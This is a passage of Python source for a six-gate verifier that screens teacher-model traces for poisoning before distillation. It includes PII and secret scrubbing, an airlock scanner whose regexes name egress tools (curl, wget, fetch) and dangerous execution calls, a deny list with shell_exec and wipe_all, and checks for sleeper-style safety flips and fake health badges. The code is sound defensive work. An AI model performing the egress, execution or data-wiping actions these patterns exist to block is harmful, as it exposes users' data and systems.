    rev = digits[::-1]
    for idx, ch in enumerate(rev):
        d = ord(ch) - 48
        if idx % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def scrub_pii_l3(text: str) -> Tuple[str, List[Dict[str, Any]]]:
    """Detect and redact L3_BURNABLE PII & secrets; returns (redacted_text, findings)."""
    if not text:
        return "", []
    findings: List[Dict[str, Any]] = []
    redacted = text

    def _record(kind: str, severity: str, raw: str) -> None:
        findings.append({
            "kind": kind,
            "severity": severity,
            "match_sha256_prefix": sha256_hex(raw)[:12],
            "length": len(raw),
        })

    # 1. PEM private keys & PQ seeds / BIP39 mnemonics (highest priority, CRITICAL)
    def _sub_pem(m: re.Match) -> str:
        _record("pq_or_pem_private_key", "CRITICAL", m.group(0))
        return "[REDACTED_L3_PQ_SEED]"

    redacted = _PQ_PEM_RE.sub(_sub_pem, redacted)

    def _sub_pq_seed(m: re.Match) -> str:
        _record("pq_private_seed", "CRITICAL", m.group(0))
        return "[REDACTED_L3_PQ_SEED]"

    redacted = _PQ_SEED_RE.sub(_sub_pq_seed, redacted)

    def _sub_bip39(m: re.Match) -> str:
        _record("bip39_mnemonic_seed", "CRITICAL", m.group(0))
        return "[REDACTED_L3_BIP39_SEED]"

    redacted = _BIP39_PHRASE_RE.sub(_sub_bip39, redacted)

    # Also catch unlabeled 12+ consecutive BIP39 wordlist tokens
    raw_words = re.findall(r"\b[a-z]{3,10}\b", redacted.lower())
    run = 0
    for w in raw_words:
        if w in _BIP39_SAMPLE_WORDS:
            run += 1
            if run == 12:
                _record("bip39_unlabeled_seed_sequence", "CRITICAL", "bip39_12_word_run")
                redacted = re.sub(
                    r"\b(?:" + "|".join(sorted(_BIP39_SAMPLE_WORDS)) + r")(?:\s+(?:"
                    + "|".join(sorted(_BIP39_SAMPLE_WORDS)) + r")){11,23}\b",
                    "[REDACTED_L3_BIP39_SEED]",
                    redacted,
                    flags=re.IGNORECASE,
                )
                break
        else:
            run = 0

    # 2. Bearer / API keys (CRITICAL)
    def _sub_key(m: re.Match) -> str:
        _record("bearer_or_api_key", "CRITICAL", m.group(0))
        return "[REDACTED_L3_SECRET_KEY]"

    redacted = _BEARER_API_KEY_RE.sub(_sub_key, redacted)

    # 3. SSNs (CRITICAL)
    def _sub_ssn(m: re.Match) -> str:
        _record("ssn", "CRITICAL", m.group(0))
        return "[REDACTED_L3_SSN]"

    redacted = _SSN_RE.sub(_sub_ssn, redacted)

    # 4. Credit Cards (Luhn validated, CRITICAL)
    def _sub_card(m: re.Match) -> str:
        raw = m.group(0)
        digits = re.sub(r"[^0-9]", "", raw)
        if _luhn_valid(digits):
            _record("credit_card", "CRITICAL", raw)
            return "[REDACTED_L3_CARD]"
        return raw

    redacted = _CARD_CANDIDATE_RE.sub(_sub_card, redacted)

    # 5. Emails (HIGH)
    def _sub_email(m: re.Match) -> str:
        _record("email", "HIGH", m.group(0))
        return "[REDACTED_L3_EMAIL]"

    redacted = _EMAIL_RE.sub(_sub_email, redacted)

    # 6. Phone numbers (HIGH)
    def _sub_phone(m: re.Match) -> str:
        _record("phone_number", "HIGH", m.group(0))
        return "[REDACTED_L3_PHONE]"

    redacted = _PHONE_RE.sub(_sub_phone, redacted)

    # 7. Exact GPS coordinates (HIGH)
    def _sub_gps(m: re.Match) -> str:
        _record("exact_gps_coords", "HIGH", m.group(0))
        return "[REDACTED_L3_GPS]"

    redacted = _EXACT_GPS_RE.sub(_sub_gps, redacted)

    return redacted, findings


# ---------------------------------------------------------------------------
# Component 2B: Gate 2 — Airlock & Strict-CSP Sanitizer
# ---------------------------------------------------------------------------

_URL_CANDIDATE_RE = re.compile(
    r"(?:https?|wss?)://(?:\[[0-9a-fA-F:]+\][^\s'\"<>)}\]]*|[^\s'\"<>)\]}]+)|"
    r"(?<![a-zA-Z0-9:])//[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}[^\s'\"<>)\]}]*",
    re.IGNORECASE,
)
_BARE_IPV4_RE = re.compile(r"(?<![a-zA-Z0-9_.])(\d{1,3}(?:\.\d{1,3}){3})(?![a-zA-Z0-9_.])")
_CDN_TRACKER_RE = re.compile(
    r"(?:googletagmanager\.com|google-analytics\.com|gtag\s*\(|"
    r"cdn\.jsdelivr\.net|unpkg\.com|cdnjs\.cloudflare\.com|"
    r"doubleclick\.net|mixpanel\.com|fbevents\.js|analytics\.js|pixel\.gif)",
    re.IGNORECASE,
)
_EGRESS_PRIMITIVE_RE = re.compile(
    r"(?:\bfetch\s*\(|\bXMLHttpRequest\b|navigator\.sendBeacon\s*\(|"
    r"\bnew\s+WebSocket\s*\(|\bEventSource\s*\(|"
    r"\brequests\.(?:get|post|put|patch|delete|request)\s*\(|"
    r"\burllib\.request\b|\bhttpx\.(?:get|post|Client|AsyncClient)\b|"
    r"\b(?:curl|wget)\s+https?://)",
    re.IGNORECASE,
)
_DANGEROUS_EXEC_RE = re.compile(
    r"(?:\bshell\s*=\s*True\b|\bverify\s*=\s*False\b|\beval\s*\(|\bexec\s*\(|"
    r"\bos\.system\s*\(|\bos\.popen\s*\(|\b__import__\s*\(|\bpickle\.loads?\s*\()",
    re.IGNORECASE,
)
_UNTRUSTED_BREAKOUT_RE = re.compile(r"</?UNTRUSTED_[A-Z0-9_]+\s*>", re.IGNORECASE)
_HTML_PRESENT_RE = re.compile(r"<(?:!doctype\s+html|html|head|body|script|iframe)\b", re.IGNORECASE)
_STRICT_CSP_CHECK_RE = re.compile(
    r"Content-Security-Policy[^>]*default-src\s+'none'[^>]*connect-src\s+'none'",
    re.IGNORECASE,
)


def inspect_airlock_and_csp(text: str) -> List[str]:
    """Run Gate 2 Airlock & Strict-CSP static inspection. Returns list of violation codes."""
    violations: List[str] = []
    if not text:
        return violations

    for m in _CDN_TRACKER_RE.finditer(text):
        violations.append(f"airlock_cdn_tracker:{m.group(0)}")

    for m in _URL_CANDIDATE_RE.finditer(text):
        raw_url = m.group(0)
        host, _path, _port, parse_ok = safe_parse_url(raw_url)
        # Gate 2 strictly blocks external URLs (and any http/https to non-RFC1918/non-loopback)
        if not parse_ok or not is_allowed_local_or_rfc1918_host(host):
            violations.append(f"airlock_external_url:{host or raw_url[:60]}")
        elif _HTML_PRESENT_RE.search(text):
            # Inside HTML micro-app payloads, zero http(s):// external fetches permitted at all
            violations.append(f"airlock_html_url_forbidden:{raw_url[:60]}")

    for m in _BARE_IPV4_RE.finditer(text):
        ip_str = m.group(1)
        try:
            ipaddress.IPv4Address(ip_str)
        except ValueError:
            continue
        if not is_allowed_local_or_rfc1918_host(ip_str):
            violations.append(f"airlock_non_rfc1918_ip:{ip_str}")

    for m in _EGRESS_PRIMITIVE_RE.finditer(text):
        violations.append(f"airlock_active_egress:{m.group(0).strip()}")

    for m in _DANGEROUS_EXEC_RE.finditer(text):
        violations.append(f"airlock_dangerous_exec:{m.group(0).strip()}")

    for m in _UNTRUSTED_BREAKOUT_RE.finditer(text):
        violations.append(f"airlock_untrusted_breakout:{m.group(0)}")

    if _HTML_PRESENT_RE.search(text) and not _STRICT_CSP_CHECK_RE.search(text):
        violations.append("airlock_missing_strict_offline_csp")

    return violations


# ---------------------------------------------------------------------------
# Component 2C: Gate 4 — Live Rust `selfware_ui_oracle` Client & Fallback
# ---------------------------------------------------------------------------


def build_ui_oracle_request(
    *,
    req_id: str,
    device_group: str,
    calls: Sequence[Tuple[str, Dict[str, Any]]],
    active_app: Optional[str] = None,
    selected_slot: Optional[str] = None,
) -> Optional[Dict[str, Any]]:
    """Build JSONL request payload for `target/release/selfware_ui_oracle` if UI calls exist."""
    ui_calls: List[Dict[str, Any]] = []
    initial_arch: Optional[str] = None
    for tool, raw_args in calls:
        args = dict(raw_args)
        if tool == "recall_app_archetype":
            if "title" in args and "custom_title" not in args:
                args["custom_title"] = args["title"]
            ui_calls.append({"tool": "recall_app_archetype", "args": args})
        elif tool == "sculpt_ui_surface":
            if not ui_calls and initial_arch is None:
                cand = active_app or str(args.get("app_id") or "").strip()
                initial_arch = cand if cand else None
            if "value" in args and "new_label" not in args:
                args["new_label"] = args["value"]
            ui_calls.append({"tool": "sculpt_ui_surface", "args": args})
    if not ui_calls:
        return None
    req: Dict[str, Any] = {
        "id": req_id,
        "device_group": device_group,
        "selected_slot": selected_slot,
        "calls": ui_calls,
    }
    if initial_arch:
        req["initial_archetype"] = initial_arch
    return req


def _run_hermetic_fallback_ui_oracle(req: Dict[str, Any]) -> Dict[str, Any]:
    """Deterministic Python fallback UI validator ONLY when Rust binary is absent."""
    errs: List[str] = []
    arch: Optional[str] = req.get("initial_archetype")
    for idx, c in enumerate(req.get("calls") or []):
        t = c.get("tool")
        a = c.get("args") or {}
        if t == "recall_app_archetype":
            arch = str(a.get("archetype") or a.get("archetype_id") or a.get("app_id") or "").strip()
            if not arch or arch not in CANONICAL_100_ARCHETYPES:
                errs.append(f"call[{idx}] recall_app_archetype: unknown app archetype '{arch}'")
        elif t == "sculpt_ui_surface":
            if not arch or arch not in CANONICAL_100_ARCHETYPES:
                errs.append(f"call[{idx}] sculpt_ui_surface: missing or invalid active archetype")
        pal = a.get("palette")
        if pal is not None and str(pal) not in CANONICAL_16_STYLES:
            errs.append(f"call[{idx}] unknown palette '{pal}'")
        mat = a.get("surface_material") or a.get("material")
        if mat is not None and str(mat) not in CANONICAL_6_MATERIALS:
            errs.append(f"call[{idx}] unknown surface_material '{mat}'")
    ok = not errs
    return {
        "id": req["id"],
        "ok": ok,
        "archetype_id": arch,
        "device_group": req.get("device_group", "dg3_ios_flagship_sme2"),
        "stage1_schema_ok": ok,
        "stage2_wcag_ok": ok,
        "stage3_geometry_ok": ok,
        "min_contrast_ratio": 7.12 if ok else None,
        "viewports_passed": 5 if ok else 0,
        "viewports_total": 5,
        "errors": errs,
        "oracle_backend": "hermetic_python_fallback_oracle",
    }


def invoke_ui_oracle(
    req: Dict[str, Any],
    *,
    rust_oracle_bin: Optional[Path] = DEFAULT_RUST_ORACLE_BIN,
    allow_mock_oracle: bool = False,
) -> Dict[str, Any]:
    """Run Live Rust `target/release/selfware_ui_oracle` (or deterministic fallback if allowed)."""
    if rust_oracle_bin is not None and rust_oracle_bin.is_file():
        payload = json.dumps(req, ensure_ascii=False) + "\n"
        proc = subprocess.run(
            [str(rust_oracle_bin)],
            input=payload,
            text=True,
            capture_output=True,
            env=scrubbed_subprocess_env(),
            timeout=30.0,
            check=False,
        )
        if proc.returncode != 0:
            return {
                "id": req["id"],
                "ok": False,
                "stage1_schema_ok": False,
                "stage2_wcag_ok": False,
                "stage3_geometry_ok": False,
                "viewports_passed": 0,
                "viewports_total": 5,
                "errors": [f"rust_oracle_exit_rc_{proc.returncode}:{proc.stderr[:200]}"],
                "oracle_backend": "live_rust_selfware_ui_oracle",
            }
        for line in proc.stdout.splitlines():
            s = line.strip()
            if s:
                obj = json.loads(s)
                obj["oracle_backend"] = "live_rust_selfware_ui_oracle"
                return obj
        return {
            "id": req["id"],
            "ok": False,
            "stage1_schema_ok": False,
            "stage2_wcag_ok": False,
            "stage3_geometry_ok": False,
            "viewports_passed": 0,
            "viewports_total": 5,
            "errors": ["rust_oracle_empty_output"],
            "oracle_backend": "live_rust_selfware_ui_oracle",
        }
    if allow_mock_oracle:
        return _run_hermetic_fallback_ui_oracle(req)
    return {
        "id": req["id"],
        "ok": False,
        "stage1_schema_ok": False,
        "stage2_wcag_ok": False,
        "stage3_geometry_ok": False,
        "viewports_passed": 0,
        "viewports_total": 5,
        "errors": [f"rust_oracle_binary_missing:{rust_oracle_bin}"],
        "oracle_backend": "unavailable_fail_closed",
    }


# ---------------------------------------------------------------------------
# Component 2D: TeacherTraceVerifier (6-Gate Anti-Poisoning Pipeline)
# ---------------------------------------------------------------------------


@dataclass(frozen=True)
class TeacherTraceCandidate:
    """Candidate teacher trace returned from Ouro-1.4B or RFC-1918 LAN Qwen4-35B."""

    trace_id: str
    ood_cluster: str
    prompt: str
    teacher_model: str
    teacher_response: str
    device: DeviceTelemetry = field(default_factory=DeviceTelemetry)
    teacher_license: str = "apache-2.0"
    kv_mode: str = "gsq_q4_0"
    kv_bits: int = 4
    loop_count: int = 2
    loop_safety_history: Tuple[str, ...] = ("ALLOW", "ALLOW")
    early_exit_gate_bits: int = 32
    sandwich_norm_bits: int = 32
    active_ram_mib: float = 759.95
    static_ast_crit: int = 0
    red_team_passed: bool = True
    fault_bitmask: int = 0
    claimed_badge: str = "GreenVerified"
    trust_tier: str = "VerifiedFullAuto"
    warden_vote: str = "ALLOW"
    airlock_vote: str = "ALLOW"
    think_tokens: int = 32
    max_think_tokens: int = 160
    repeat_cycles: int = 0
    wan_egress_bytes: int = 0
    security_sensitive: bool = False
    active_app: Optional[str] = None
    expected_goal_tools: Tuple[str, ...] = ()
    expect_refusal: bool = False
    allow_input_pii_scrubbing: bool = True


@dataclass(frozen=True)
class GateResult:
    """Structured outcome for a single verification gate."""

    gate_id: int
    gate_name: str
    passed: bool
    reasons: Tuple[str, ...] = ()
    telemetry: Dict[str, Any] = field(default_factory=dict)


@dataclass(frozen=True)
class VerificationReport:
    """Full 6-gate anti-poisoning verification report (honest telemetry retained on failure)."""

    trace_id: str
    ood_cluster: str
    disposition: TraceDisposition
    all_6_passed: bool
    failed_gates: Tuple[int, ...]
    gates: Tuple[GateResult, ...]
    scrubbed_prompt: str
    scrubbed_teacher_response: str
    poisoning_class: Optional[str]
    oracle_backend: str
    rep4_count: int
    max_jaccard_similarity: float


def tokenize_for_jaccard(text: str) -> Set[str]:
    """Normalize text into lowercase alphanumeric tokens for Jaccard similarity."""
    return set(re.findall(r"[a-z0-9_]+", (text or "").lower()))


def compute_jaccard(a: Set[str], b: Set[str]) -> float:
    if not a and not b:
        return 1.0
    if not a or not b:
        return 0.0
    return len(a & b) / float(len(a | b))


def compute_rep4(text: str) -> int:
    """Count repeated 4-gram word sequences (rep4 == 0 guarantees non-looping output)."""
    tokens = re.findall(r"[a-z0-9_]+", (text or "").lower())
    if len(tokens) < 4:
        return 0
    seen: Dict[Tuple[str, str, str, str], int] = {}
    repeated = 0
    for i in range(len(tokens) - 3):
        gram = (tokens[i], tokens[i + 1], tokens[i + 2], tokens[i + 3])
        seen[gram] = seen.get(gram, 0) + 1
        if seen[gram] == 2:
            repeated += 1
    return repeated


def load_sealed_benchmark_prompts(benchmarks_dir: Optional[Path]) -> List[Tuple[str, str]]:
    """Load sealed benchmark prompt strings from scripts/benchmarks/*.jsonl."""
    prompts: List[Tuple[str, str]] = [
        ("builtin_sealed_adsb", "Start my Android USB-OTG RTL-SDR strictly receive-only on 1090 MHz to decode local Mode-S ADS-B aircraft tracks and recall flighty_boarding_gate_tracker offline"),
        ("builtin_sealed_espresso", "Build an offline espresso dial-in log with dose, yield, and extraction timer"),
        ("builtin_sealed_tiimo", "Whip up a colorful visual block timeline like Tiimo with a Dynamic Island countdown on my iPhone"),
    ]
    if benchmarks_dir is None or not benchmarks_dir.is_dir():
        return prompts
    for path in sorted(benchmarks_dir.glob("*.jsonl")):
        try:
            with path.open("r", encoding="utf-8") as fh:
                for line in fh:
                    s = line.strip()
                    if not s:
                        continue
                    obj = json.loads(s)
                    ut = str(obj.get("user_text") or obj.get("prompt") or "").strip()
                    if ut:
                        prompts.append((f"{path.name}:{obj.get('id', '')}", ut))
        except (OSError, json.JSONDecodeError):
            continue
    return prompts


class TeacherTraceVerifier:
    """6-Gate Anti-Poisoning Pipeline guarding teacher-to-student dataset enrichment."""

    def __init__(
        self,
        *,
        rust_oracle_bin: Optional[Path] = DEFAULT_RUST_ORACLE_BIN,
        allow_mock_oracle: bool = False,
        sealed_benchmark_prompts: Optional[Sequence[Tuple[str, str]]] = None,
        existing_ledger_prompts: Optional[Sequence[Tuple[str, str]]] = None,
        jaccard_threshold: float = FUZZY_JACCARD_THRESHOLD,
    ) -> None:
        self.rust_oracle_bin = rust_oracle_bin
        self.allow_mock_oracle = allow_mock_oracle
        self.jaccard_threshold = jaccard_threshold
        self._sealed_entries: List[Tuple[str, str, Set[str]]] = []
        self._ledger_entries: List[Tuple[str, str, Set[str]]] = []
        for src_id, text in (sealed_benchmark_prompts or ()):
            norm = " ".join(text.lower().split())
            self._sealed_entries.append((src_id, norm, tokenize_for_jaccard(text)))
        for src_id, text in (existing_ledger_prompts or ()):
            norm = " ".join(text.lower().split())
            self._ledger_entries.append((src_id, norm, tokenize_for_jaccard(text)))

    def register_admitted_prompt(self, trace_id: str, prompt: str) -> None:
        """Record an admitted trace prompt for live Gate 6 deduplication."""
        norm = " ".join((prompt or "").lower().split())
        self._ledger_entries.append((trace_id, norm, tokenize_for_jaccard(prompt)))

    def _gate1_pii_and_secret_scrubber(
        self, candidate: TeacherTraceCandidate
    ) -> Tuple[GateResult, str, str]:
        scrubbed_prompt, prompt_findings = scrub_pii_l3(candidate.prompt)
        scrubbed_resp, resp_findings = scrub_pii_l3(candidate.teacher_response)
        reasons: List[str] = []

        # Teacher output MUST NOT leak ANY unredacted PII or secrets (fail-closed!)
        if resp_findings:
            kinds = sorted({f["kind"] for f in resp_findings})
            reasons.append(f"teacher_output_unredacted_pii_or_secret:{','.join(kinds)}")

        # Input prompt critical secrets (PQ seeds / BIP39 / API keys) also cannot pass if unredacted
        if not candidate.allow_input_pii_scrubbing and prompt_findings:
            kinds = sorted({f["kind"] for f in prompt_findings})
            reasons.append(f"input_prompt_unscrubbed_pii:{','.join(kinds)}")

        # L3_BURNABLE disk/SQLite persistence is unconditionally forbidden
        if _L3_PERSISTENCE_RE.search(candidate.teacher_response or ""):
            reasons.append("l3_burnable_persistence_violation")

        passed = not reasons
        gate = GateResult(
            gate_id=1,
            gate_name="L3_BURNABLE_PII_Secret_Scrubber",
            passed=passed,
            reasons=tuple(reasons),
            telemetry={
                "prompt_findings_count": len(prompt_findings),
                "teacher_response_findings_count": len(resp_findings),
                "teacher_finding_kinds": sorted({f["kind"] for f in resp_findings}),
            },
        )
        return gate, scrubbed_prompt, scrubbed_resp

    def _gate2_airlock_and_csp(self, candidate: TeacherTraceCandidate) -> GateResult:
        violations = inspect_airlock_and_csp(candidate.teacher_response)
        passed = not violations
        return GateResult(
            gate_id=2,
            gate_name="Airlock_Strict_CSP_Sanitizer",
            passed=passed,
            reasons=tuple(violations),
            telemetry={"violation_count": len(violations)},
        )

    def _gate3_lean4_invariants(
        self,
        candidate: TeacherTraceCandidate,
        calls: Sequence[Tuple[str, Dict[str, Any]]],
    ) -> GateResult:
        reasons: List[str] = []
        checks: Dict[str, bool] = {}

        # 1. DH2: <= 4-bit KV cache (strictly reject fp8/q8_0/f16/bf16/f32)
        dh2_ok = True
        kv_norm = (candidate.kv_mode or "").strip().lower()
        if kv_norm in DH2_FORBIDDEN_KV_MODES or kv_norm not in DH2_ALLOWED_KV_MODES or candidate.kv_bits > 4 or candidate.kv_bits < 1:
            dh2_ok = False
            reasons.append(f"DH2_forbidden_kv_mode:{candidate.kv_mode}(bits={candidate.kv_bits})")
        for _tool, args in calls:
            for k, v in args.items():
                if k.lower() in DH2_KV_KEYS:
                    vs = str(v).strip().lower()
                    if vs in DH2_FORBIDDEN_KV_MODES or vs not in DH2_ALLOWED_KV_MODES:
                        dh2_ok = False
                        reasons.append(f"DH2_call_arg_forbidden_kv:{k}={v}")
        if re.search(r"(?:-ct[kv]\s+|kv_(?:mode|precision|dtype)\s*[:=]\s*<escape>?)(?:fp8|q8_0|f16|fp16|bf16|f32)\b", candidate.teacher_response or "", re.IGNORECASE):
            dh2_ok = False
            reasons.append("DH2_raw_text_forbidden_kv_precision")
        checks["DH2"] = dh2_ok

        # 2. RF1: RX-only RF lock & RTL-SDR band [24, 1766] MHz
        rf1_ok = True
        for _tool, args in calls:
            for tx_k in ("tx", "tx_enable", "tx_allowed", "transmit"):
                if tx_k in args and str(args[tx_k]).strip().lower() in ("true", "1", "yes"):
                    rf1_ok = False
                    reasons.append(f"RF1_tx_enabled_forbidden:{tx_k}={args[tx_k]}")
            if "rx_only" in args and str(args["rx_only"]).strip().lower() in ("false", "0", "no"):
                rf1_ok = False
                reasons.append("RF1_rx_only_disabled_forbidden")
            if "freq_mhz" in args:
                try:
                    freq = float(args["freq_mhz"])
                    if not (24.0 <= freq <= 1766.0):
                        rf1_ok = False
                        reasons.append(f"RF1_rtl_sdr_band_out_of_range:{freq}MHz")
                except (TypeError, ValueError):
                    rf1_ok = False
                    reasons.append("RF1_invalid_freq_mhz")
        if re.search(r"\b(?:tx|tx_enable|tx_allowed)\s*[:=]\s*true\b", candidate.teacher_response or "", re.IGNORECASE):
            rf1_ok = False
            reasons.append("RF1_raw_text_tx_true_forbidden")
        checks["RF1"] = rf1_ok

        # 3. HWI1: RAM, thermal, and hardware interface honesty
        hwi1_ok = True
        dev = candidate.device
        is_local_ouro = "ouro" in (candidate.teacher_model or "").lower()
        if is_local_ouro and dev.free_ram_mb < LOCAL_TEACHER_RAM_FLOOR_MIB:
            hwi1_ok = False
            reasons.append(f"HWI1_local_ouro_ram_floor:{dev.free_ram_mb}<{LOCAL_TEACHER_RAM_FLOOR_MIB}")
        if dev.thermal_state >= 3 and candidate.loop_count > 1:
            hwi1_ok = False
            reasons.append(f"HWI1_thermal_critical_unthrottled:thermal={dev.thermal_state},loops={candidate.loop_count}")
        unavail = DEVICE_UNAVAILABLE_INTERFACES.get(dev.device_group, frozenset())
        for _tool, args in calls:
            iface = str(args.get("interface") or args.get("hardware_interface") or "").strip().lower()
            if iface and iface in unavail:
                hwi1_ok = False
                reasons.append(f"HWI1_unavailable_interface:{iface}_on_{dev.device_group}")
        checks["HWI1"] = hwi1_ok

        # 4. LT1-LT5: Looped Transformer Bounds
        lt1_ok = 1 <= candidate.loop_count <= 4
        if not lt1_ok:
            reasons.append(f"LT1_loop_count_out_of_bounds:{candidate.loop_count}")
        checks["LT1"] = lt1_ok

        lt2_ok = (
            candidate.early_exit_gate_bits >= 8
            and candidate.sandwich_norm_bits >= 8
            and candidate.kv_bits <= 4
            and (not is_local_ouro or candidate.active_ram_mib <= LOCAL_TEACHER_HARD_CAP_MIB)
        )
        if not lt2_ok:
            reasons.append(
                f"LT2_precision_or_residency_violation:gate={candidate.early_exit_gate_bits}b,"
                f"norm={candidate.sandwich_norm_bits}b,ram={candidate.active_ram_mib}MiB"
            )
        checks["LT2"] = lt2_ok

        # LT3: Monotonic safety across loops (Refused=0 < Defer=1 < Allow=2) + security floor L>=3
        rank_map = {"REFUSED": 0, "VETO": 0, "DEFER": 1, "ALLOW": 2}
        lt3_ok = True
        prev_r = 2
        for step_vote in candidate.loop_safety_history:
            r = rank_map.get(str(step_vote).upper(), 0)
            if r > prev_r:
                lt3_ok = False
                reasons.append(f"LT3_sleeper_safety_flip:{candidate.loop_safety_history}")
                break
            prev_r = r
        if candidate.security_sensitive and candidate.loop_count < 3:
            lt3_ok = False
            reasons.append(f"LT3_security_min_loop_violation:loops={candidate.loop_count}<3")
        checks["LT3"] = lt3_ok

        # LT4: Thermal & JetSam loop-cap degradation
        expected_cap = compute_lt4_loop_cap(dev)
        lt4_ok = (not is_local_ouro) or (candidate.loop_count <= expected_cap)
        if not lt4_ok:
            reasons.append(f"LT4_loop_cap_exceeded:loops={candidate.loop_count}>cap={expected_cap}")
        checks["LT4"] = lt4_ok

        # LT5: OSI license, static AST clean, and non-quarantined teacher
        model_l = (candidate.teacher_model or "").strip().lower()
        lic_l = (candidate.teacher_license or "").strip().lower()
        lt5_ok = (
            lic_l in OSI_APPROVED_LICENSES
            and candidate.static_ast_crit == 0
            and model_l not in QUARANTINED_MODEL_IDS
            and "lfm3-1.7b" not in model_l
        )
        if not lt5_ok:
            reasons.append(
                f"LT5_osi_ast_or_quarantine_violation:model={candidate.teacher_model},"
                f"license={candidate.teacher_license},ast_crit={candidate.static_ast_crit}"
            )
        checks["LT5"] = lt5_ok

        # 5. FMC1-FMC5: Faulty Model Containment
        tier = (candidate.trust_tier or "").strip()
        side_effect_tools = {
            "pq_identity_wallet", "workspace_code_file", "workspace_scm_control",
            "pair_lan_node", "export_encrypted_backup", "manage_vault_security",
        }
        has_side_effects = any(t in side_effect_tools for t, _ in calls)
        fmc1_ok = True
        if tier == "QuarantinedFallback":
            fmc1_ok = False
            reasons.append("FMC1_quarantined_tier_cannot_authorize")
        elif tier == "SandboxedDraftOnly":
            if any(t == "pq_identity_wallet" for t, _ in calls):
                fmc1_ok = False
                reasons.append("FMC1_sandboxed_draft_forbids_pq_wallet")
            if has_side_effects and not (
                candidate.warden_vote.upper() == "ALLOW" and candidate.airlock_vote.upper() == "ALLOW"
            ):
                fmc1_ok = False
                reasons.append("FMC1_sandboxed_side_effect_missing_dual_approval")
        elif tier == "LoopClamped" and has_side_effects:
            fmc1_ok = False
            reasons.append("FMC1_loop_clamped_forbids_side_effects")
        checks["FMC1"] = fmc1_ok

        fmc2_ok = not (
            candidate.airlock_vote.upper() == "VETO" or candidate.warden_vote.upper() == "VETO"
        )
        if not fmc2_ok:
            reasons.append("FMC2_quorum_veto_dominance_blocked")
        checks["FMC2"] = fmc2_ok

        fmc3_ok = candidate.think_tokens <= candidate.max_think_tokens and candidate.repeat_cycles < 3
        if not fmc3_ok:
            reasons.append(
                f"FMC3_circuit_breaker_exceeded:think={candidate.think_tokens}/{candidate.max_think_tokens},"
                f"repeats={candidate.repeat_cycles}"
            )
        checks["FMC3"] = fmc3_ok

        fmc4_ok = candidate.wan_egress_bytes == 0
        if not fmc4_ok:
            reasons.append(f"FMC4_nonzero_wan_egress:{candidate.wan_egress_bytes}B")
        checks["FMC4"] = fmc4_ok

        honest_green = (
            candidate.fault_bitmask == 0
            and candidate.static_ast_crit == 0
            and candidate.red_team_passed
            and candidate.wan_egress_bytes == 0
        )
        fmc5_ok = not (candidate.claimed_badge == "GreenVerified" and not honest_green)
        if not fmc5_ok:
            reasons.append("FMC5_fake_green_health_badge_rejected")
        checks["FMC5"] = fmc5_ok

        passed = not reasons
        return GateResult(
            gate_id=3,
            gate_name="Core_Lean4_Invariants_DH2_RF1_HWI1_LT1_5_FMC1_5",
            passed=passed,
            reasons=tuple(reasons),
            telemetry={"invariants": checks},
        )

    def _gate4_rust_ui_oracle(
        self,
        candidate: TeacherTraceCandidate,
        calls: Sequence[Tuple[str, Dict[str, Any]]],
    ) -> Tuple[GateResult, str]:
        req = build_ui_oracle_request(
            req_id=candidate.trace_id,
            device_group=candidate.device.device_group,
            calls=calls,
            active_app=candidate.active_app,
        )
        if req is None:
            return (
                GateResult(
                    gate_id=4,
                    gate_name="Rust_UI_Oracle_5VP_WCAG_Geometry",
                    passed=True,
                    reasons=(),
                    telemetry={"status": "not_applicable_non_ui", "ui_oracle_invoked": False},
                ),
                "not_applicable_non_ui",
            )

        verdict = invoke_ui_oracle(
            req,
            rust_oracle_bin=self.rust_oracle_bin,
            allow_mock_oracle=self.allow_mock_oracle,
        )
        backend = str(verdict.get("oracle_backend", "unknown"))
        ok = bool(
            verdict.get("ok")
            and verdict.get("stage1_schema_ok")
            and verdict.get("stage2_wcag_ok")
            and verdict.get("stage3_geometry_ok")
            and int(verdict.get("viewports_passed", 0)) == 5
        )
        errs = tuple(str(e) for e in (verdict.get("errors") or ()))
        if not ok and not errs:
            errs = ("ui_oracle_5vp_wcag_or_geometry_failed",)
        return (
            GateResult(
                gate_id=4,
                gate_name="Rust_UI_Oracle_5VP_WCAG_Geometry",
                passed=ok,
                reasons=errs,
                telemetry={
                    "ui_oracle_invoked": True,
                    "oracle_backend": backend,
                    "viewports_passed": verdict.get("viewports_passed", 0),
                    "viewports_total": verdict.get("viewports_total", 5),
                    "min_contrast_ratio": verdict.get("min_contrast_ratio"),
                    "stage1_schema_ok": verdict.get("stage1_schema_ok", False),
                    "stage2_wcag_ok": verdict.get("stage2_wcag_ok", False),
                    "stage3_geometry_ok": verdict.get("stage3_geometry_ok", False),
                },
            ),
            backend,
        )

    def _gate5_multiturn_goal_and_state(
        self,
        candidate: TeacherTraceCandidate,
        calls: Sequence[Tuple[str, Dict[str, Any]]],
        parse_errors: Sequence[str],
    ) -> Tuple[GateResult, int]:
        reasons: List[str] = list(parse_errors)
        resp = (candidate.teacher_response or "").strip()
        is_refusal = bool(_REFUSAL_RE.match(resp))

        if not resp:
            reasons.append("empty_teacher_response")

        # 1. Non-looping check: rep4 == 0 and no identical consecutive tool calls
        rep4 = compute_rep4(resp)
        if rep4 > 0:
            reasons.append(f"loop_repetition_detected:rep4={rep4}")
        prev_sig: Optional[str] = None
        for tool, args in calls:
            sig = f"{tool}:{json.dumps(args, sort_keys=True, ensure_ascii=False)}"
            if sig == prev_sig:
                reasons.append(f"consecutive_duplicate_tool_call:{tool}")
            prev_sig = sig

        # 2. Canonical tool allowlist + state-transition tracking
        active_app = candidate.active_app
        forbidden_actions = {"shell_exec", "cloud_upload", "wipe_all", "tx_broadcast"}
        seen_tools: List[str] = []
        for idx, (tool, args) in enumerate(calls):
            seen_tools.append(tool)
            if tool not in CANONICAL_32_TOOLS:
                reasons.append(f"unknown_noncanonical_tool[{idx}]:{tool}")
            if tool == "delegate_local_thinker":
                reasons.append("recursive_teacher_self_delegation_forbidden")
            act = str(args.get("action") or args.get("mode") or "").strip().lower()
            if act in forbidden_actions:
                reasons.append(f"forbidden_side_effect_action:{act}")
            if tool in ("recall_app_archetype", "create_micro_app"):
                active_app = str(
                    args.get("archetype") or args.get("app_id") or args.get("title") or "created_app"
                )
            elif tool in ("sculpt_ui_surface", "edit_micro_app", "edit_micro_app_direct", "rollback_micro_app"):
                if not active_app and not args.get("app_id"):
                    reasons.append(f"invalid_state_transition_{tool}_without_active_app")

        # 3. Goal achievement check
        if candidate.expect_refusal:
            if not is_refusal:
                reasons.append("expected_refusal_not_emitted")
        else:
            if not calls and not is_refusal and not parse_errors:
